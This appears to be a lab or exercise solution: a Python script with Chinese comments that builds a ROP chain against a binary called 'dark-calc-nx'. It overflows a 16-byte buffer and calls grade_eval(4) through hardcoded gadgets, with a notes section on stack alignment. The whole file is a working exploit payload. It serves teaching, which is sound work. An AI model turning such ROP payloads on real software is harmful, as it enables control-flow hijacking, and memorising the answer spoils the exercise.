#!/usr/bin/env python3
"""Task 3: ROP —— attack/dark-calc-nx

目标：grade_eval(4)，输出 "Hope A will be your grade!"。

约束：栈不可执行 + 栈地址随机 + Non-PIE（.text 地址固定，gadget 可以硬编码）。

gadget（都在 0x4019d0..0x401ae3 这个窗口里，按字节错位找）：
    0x401a33  pop rdi ; ret           ; 来自 0x401a32 的 41 5f 之后的 5f
    0x401a34  ret                     ; 52 行的 c3，用来补 8 字节栈对齐
    0x401978  grade_eval
    0x4016e0  exit@plt

栈对齐：input 的 rbp 一定 16 字节对齐，所以 ret 之后 rsp = rbp+16 也是 16 对齐。
但 SysV ABI 要求函数入口 rsp%16==8，差一档。链里那句单独的 `ret`
就是垫片，把 rsp 再往前推 8 字节，否则 printf 内部的 movaps 会裂。

链（rbp+8 起）：
    rbp+0x08  pop rdi ; ret
    rbp+0x10  4
    rbp+0x18  ret                  <- 对齐垫片
    rbp+0x20  grade_eval
    rbp+0x28  pop rdi ; ret
    rbp+0x30  0
    rbp+0x38  exit@plt

saved rbp（rbp+0）随便填：input 的 leave 是 `mov rsp,rbp ; pop rbp`，
mov 用的是寄存器 rbp 而不是栈上的值，所以只要不把它填成会立刻解引用
的东西就行。
"""
import struct
import sys

POP_RDI = 0x401A33    # 5f c3
RET     = 0x401A34    # c3
GRADE   = 0x401978
EXIT    = 0x4016E0

chain  = struct.pack('<Q', POP_RDI)
chain += struct.pack('<Q', 4)                    # grade = 4
chain += struct.pack('<Q', RET)                  # 栈对齐垫片
chain += struct.pack('<Q', GRADE)
chain += struct.pack('<Q', POP_RDI)
chain += struct.pack('<Q', 0)                    # exit status
chain += struct.pack('<Q', EXIT)

payload  = b'A' * 0x10                            # expression[16]
payload += b'B' * 0x08                            # saved rbp（无所谓）
payload += chain                                  # 返回地址及之后

sys.stdout.buffer.write(payload)
